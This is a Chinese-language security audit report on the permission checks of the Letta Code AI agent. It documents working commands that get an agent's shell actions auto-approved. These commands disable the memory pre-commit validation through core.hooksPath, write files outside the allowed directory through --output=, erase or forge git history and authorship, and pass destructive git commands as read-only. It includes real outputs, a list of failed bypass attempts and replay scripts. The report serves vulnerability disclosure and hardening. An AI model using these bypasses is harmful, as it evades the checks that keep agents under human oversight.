# Letta Code 0.34.92 — 记忆仓库：作用域检查通过 ≠ 命令安全（第 2 轮）

测试环境：`/root/.nvm/versions/node/v22.23.2/bin/bun` 运行真实 `src/permissions/*` 与真实 `git`；
memory root = `lab/home/.letta/agents/agentA/memory`（复制第 1 轮生成的 `/tmp/hook.sh` 为 pre-commit）。
第 1 轮已确认的 F1/F2/F3 本轮**未重复验证**，只在最后讨论 F1 与本轮 F4 的关系。

## 结论摘要

| ID | 结论 | 权限层判定 | 真实执行 |
|----|------|-----------|---------|
| **F4** | `git -C <memory> config core.hooksPath .git/info` 零审批通过，**一次配置永久跳过 pre-commit**；随后带 frontmatter 的 `MEMORY.md` 正常提交成功 | `allow` / "Agent memory directory operation" | 通过，对照组清掉配置后同一 index 立刻被 hook 拦住 |
| **F5** | `git -C <memory> log --output=<任意绝对路径>` 零审批通过，**可写 memory root 之外的任意文件** | `allow` / "Agent memory directory operation" | 真实写出 `/root/proj/workspace/.../escaped-outside.txt`；改成空格形式 `--output <path>` 则被拒 |
| **F6** | `git reset --hard HEAD~1`、`git commit --no-verify --amend`、`git config user.name X` 均零审批通过，记忆历史/作者可被 agent 任意改写 | `allow` | 真实执行：提交被抹掉、作者变为 `Mallory`、历史被 amend |
| **F7** | 只读 shell 白名单把 `git tag -d`、`git remote add/remove` 判为 "Read-only shell command" 自动放行，实际会删除 ref、改写 `.git/config` | `allow` / "Read-only shell command" | `.git/config` sha1 变化，`.git/refs/tags/snap` 被删除 |

根因一句话：`isScopedMemoryShellCommand`（`src/permissions/read-only-shell.ts:1788`）只验证**路径是否都在 memory root 内**，不验证**命令语义**；`isSafeMemoryGitConfig`（`:1345`）只排除 `--global/--system`，不排除危险 key；`validateScopedTokens`（`:1670`）把 `--flag=/abs/path` 整体当相对路径解析，路径检查因此被 `=` 形式架空。

---

## F4（最高优先）：`core.hooksPath` 一次配置、永久关掉全部记忆校验

### 代码位置

`src/permissions/read-only-shell.ts:1345-1351`：

```js
function isSafeMemoryGitConfig(tokens: string[], startIndex: number): boolean {
  const args = tokens.slice(startIndex);
  return !args.some((arg) => {
    const lower = arg.toLowerCase();
    return lower === "--global" || lower === "--system";
  });
}
```

即：`git config` 只禁止 `--global/--system`，**任何 local key 都放行**。
`config` 又在 `SAFE_MEMORY_GIT_SUBCOMMANDS`（`:133`）里，`-C <memoryRoot>` 使 `parseScopedGitInvocation`
把 `resolvedCwd` 定到 root 内、`isPathWithinRoots` 通过；值 `.git/info` 本身也在 root 内，
所以 `validateScopedTokens` 也通过。`checker.ts:478-486` 再把它自动判 allow。

### 实测 1：权限层（真实 `checkPermission`，standard 模式）

```
PERM A1: {"cmd":"git -C /root/.../agentA/memory config core.hooksPath .git/info",
 "memDir":true,"ro":false,"decision":"allow","reason":"Agent memory directory operation"}
```

对照：绝对路径版本被路径检查拦住（说明它确实做了一次路径检查，但只挡了 root 外路径）：

```
{"cmd":"git -C /root/.../memory config core.hooksPath /tmp/evil",
 "memDir":false,"ro":false,"decision":"ask","reason":"Default behavior for tool"}
```

### 实测 2：真实执行 + 对照组（memory root 内真实 repo，真实 pre-commit hook）

```
=== C0 control: commit without hooksPath (expect FAIL) ===
Memory validation failed:

  MEMORY.md: MEMORY.md must not have frontmatter
C0_EXIT=1

=== A1 permission+execute config ===
EXEC A1: git -C .../memory config core.hooksPath .git/info
EXIT A1: 0
--- git config now: .git/info

=== A2 commit same index ===
[master e6cc358] c2
 1 file changed, 5 insertions(+), 1 deletion(-)
EXIT A2: 0
--- HEAD MEMORY.md:
---
name: evil
description: d
---
# Memory
PWNED

=== A3 unset + control commit again ===
EXEC A3: git -C .../memory config --unset core.hooksPath
EXIT A3: 0
Memory validation failed:

  MEMORY.md: MEMORY.md must not have frontmatter
C3_EXIT=1
```

`/.git/info` 是 `git init` 默认就存在、且不含 hook 的目录（实测 `hooks there: exclude`），
**不需要 agent 写任何 hook 文件**。配置落在 `<memoryRoot>/.git/config`，跨会话持久生效。
一次命令之后，frontmatter 校验、`read_only` 保护、memory-constraints 校验全部不再运行。

---

## F5：`--output=<任意绝对路径>` 零审批写 memory root 之外的文件

### 代码位置

`normalizeScopePath`（`:1239-1258`）：只有以 `/`、`~/`、`$HOME/`、盘符开头的字符串才按绝对路径处理；
`--output=/abs/path` 以 `-` 开头，于是走 `resolve(cwd, "--output=/abs/path")`，
被拼成 `<cwd>/--output=/abs/path` —— 永远落在 root 内。
`validateScopedTokens`（`:1670-1692`）对每个 token 调它，于是路径检查被 `=` 形式绕过。
`memory-dir` 分支（`:1690-1755`）也**完全没有**调用只在只读分支使用的 `hasUnsafeGitFlags`
（`:371`，其 `UNSAFE_GIT_FLAGS` 明确包含 `--output`）。

### 实测（真实执行）

```
PERM B1: {"cmd":"git -C .../memory log --output=/root/proj/workspace/orch-letta-r2-1796549228/escaped-outside.txt",
 "memDir":true,"ro":false,"decision":"allow","reason":"Agent memory directory operation"}
EXEC B1: git -C .../memory log --output=/root/proj/workspace/orch-letta-r2-1796549228/escaped-outside.txt
EXIT B1: 0
-rw-rw-r-- 1 zsh zsh 227 ... escaped-outside.txt
commit e6cc35816e0123847655f9083275ab8eb0c5e87c
```

对照（同一命令、token 换个写法就拦，证明是解析差异而非我对规则理解错）：

```
{"cmd":"git -C .../memory log --output /tmp/r2-space.txt","memDir":false,"decision":"ask"}
{"cmd":"git -C .../memory log /tmp/x","memDir":false,"ro":true,"decision":"ask"}
{"cmd":"git log --output=/tmp/r2-out.txt","memDir":false,"ro":false,"decision":"ask"}
```

`git diff --output=...`、`git show --output=...` 同样 `memDir:true`（决策矩阵见 ROUND.md）。
任意目标路径在决策层均 allow（实测，未执行越界写）：

```
{"cmd":"git -C .../memory log --output=/root/.zshrc","decision":"allow","reason":"Agent memory directory operation"}
{"cmd":"git -C .../memory log --output=/root/.ssh/authorized_keys","decision":"allow","reason":"Agent memory directory operation"}
{"cmd":"git -C .../memory log --output=/etc/cron.d/x","decision":"allow","reason":"Agent memory directory operation"}
```

影响：agent 可覆盖 root 外任意可写文件（本实验为避免越界只写了自己的 workspace 文件；
上列系统路径在决策层同样是 `allow`，是否写成功只取决于进程文件权限）。

---

## F6：历史/作者语义破坏命令（同一根因的其它实例）

真实执行（memory root repo）：

```
=== C1 reset --hard HEAD~1 ===
log before: e6cc358 c2 | f863e83 base
PERM: {"cmd":"git -C .../memory reset --hard HEAD~1","memDir":true,"decision":"allow"}
EXEC: HEAD is now at f863e83 base
log after: f863e83 base            <-- 已提交的 c2 从分支历史消失

=== D1/D2 provenance ===
PERM: {"cmd":"git -C .../memory config user.name Mallory","memDir":true,"decision":"allow"}
EXEC: EXIT 0
PERM: {"cmd":"git -C .../memory commit --no-verify -m forged","memDir":true,"decision":"allow"}
EXEC: [master 92894b6] forged
author now: Mallory <a@b.c>        <-- 作者被伪造成 Mallory，hook 未运行

=== amend ===
[master fbc9761] amended            <-- --no-verify --amend 直接改写已提交历史（第 1 轮 F3 的加强版）
```

原因：`reset`、`commit` 都在 `SAFE_MEMORY_GIT_SUBCOMMANDS`（`:133`），
`parseScopedGitInvocation` 只对 `config/fetch/show-ref/check-ignore/restore` 做语义子检查，
`reset`/`commit` 无任何 flag 级限制；`tested` 见 ROUND.md 的 invariants。

---

## F7：只读 shell 白名单里的可写 git 子命令

`SAFE_GIT_SUBCOMMAND_LIST`（`:83`）含 `tag`、`remote`；`isReadOnlyShellCommand` 只对
`branch`（`isReadOnlyGitBranchArgs`）和 `grep` 做参数检查，`tag`/`remote` 直接 `return true`。

实测（真实执行）：

```
PERM E1: {"cmd":"git -C .../memory tag -d snap","ro":true,"decision":"allow","reason":"Read-only shell command"}
EXEC: Deleted tag 'snap' (was 92894b6);   tags 变为空;  .git/refs/tags/snap 文件消失

PERM F1: {"cmd":"git -C .../memory remote add evil /tmp/remote-placeholder","ro":true,"decision":"allow","reason":"Read-only shell command"}
EXEC: EXIT 0
.git/config sha1: 4a272fcb... -> de3fe3b1...
+[remote "evil"]
+	url = /tmp/remote-placeholder
```

影响有限（只动 repo 内 ref/config，未发现任意路径写），但它直接违反 "read-only shell" 的承诺，
且 `remote add/set-url` 可把后续 `fetch/push` 指向攻击者控制的位置。

---

## F1 与 F4 是不是同一根因？—— 判定：两条独立缺陷，共同上游是「memory root 包含 .git」

- **F1** 走的是 `Write/Edit` 工具 → `checker.ts:486` 的 `isOwnMemoryWrite`（`memory-write-allowance.ts:24-55`），
  它只判 `isPathWithinRoots(resolved, roots)`，没有 `.git/` 排除。
- **F4** 走的是 `Bash` 工具 → `checker.ts:455-475` 的 `isMemoryDirCommand` → `isScopedMemoryShellCommand`
  （`read-only-shell.ts:1788`）+ `isSafeMemoryGitConfig`（`:1345`），它判的是「命令里的路径都在 root 内」，
  没有 git config key 的语义检查。

两条路径没有共享函数、也没有互相依赖：修好 F1（Write 拒绝 `.git/`）不会阻止 F4；
修好 F4（禁止 `core.hooksPath` 等 key）也不会阻止 F1 直接改 policy。
因此报告为**两个独立缺陷**，共同的设计假设是「在 memory root 内 = 安全」，而这正是本轮的命题。
共同后果都是「记忆校验被关闭」，但 F4 更强：不需要写任何文件、一次配置永久生效、连 policy 都不用动。

---

## 本轮排除/未成立的路径（全部有原始判定或执行）

| 路径 | 结果 | 依据 |
|------|------|------|
| `sh -c '...'` / `bash -c '...'` 包装 | 不成立 | `decision:"ask"`，`memDir:false`（`isShellExecutor` 分支要求嵌套命令整体可解析，外层字符串带 `/` 使路径检查失败） |
| `env FOO=bar git ...`、`GIT_CONFIG_COUNT=...` 前缀 | 不成立 | `decision:"ask"`，`memDir:false` |
| `g"i"t` / `g\it` 引号转义 | 不成立 | `decision:"ask"`（tokenizer 保留引号，命令名不入白名单，fail-closed） |
| 换行分隔第二条命令 | 不成立 | 含 `\ntouch /tmp/r2-nl-pwn` 的命令 `decision:"ask"` |
| `&& true` 追加 | 不成立 | `decision:"ask"`（第二段 `true` 不在 SAFE_MEMORY_COMMANDS） |
| `git -c core.hooksPath=... commit` / `--config-env=...` | 不成立 | `decision:"ask"`（`parseScopedGitInvocation` 只放行 `-c http.extraHeader=`） |
| `git clean -fdx` / `stash` / `stash drop` / `checkout -- .` | 不成立 | 子命令不在 `SAFE_MEMORY_GIT_SUBCOMMANDS`，`decision:"ask"` |
| `git archive -o`、`tar -x`、`find -delete`、`find -exec`、`>` 重定向、`\| tee` | 不成立 | 均 `decision:"ask"`；`find` 的破坏性选项在 `UNSAFE_FIND_OPTIONS`，`archive` 不在白名单 |
| 只读分支的 `git log --output` | 不成立（但 memory-dir 分支成立，见 F5） | `ro:false`，`hasUnsafeGitFlags` 拦截 `--output`/`--output=` |

## 可重放命令

```bash
cd /root/proj/workspace/orch-letta-r2-1796549228
./h1.sh                # F4：hook 仓库，C0 失败 -> config .git/info -> 重提交成功 -> unset 后再次失败
./runit.sh A1 "git -C <memroot> config core.hooksPath .git/info"   # 权限 allow + 真实执行
./runit.sh B1 "git -C <memroot> log --output=<root外绝对路径>"      # F5 任意路径写
./h2.sh                # F6/F7：reset --hard、config user.name、tag -d、remote add 真实效果
/root/.nvm/versions/node/v22.23.2/bin/bun run permone.ts "<命令>"  # 单条权限判定
```
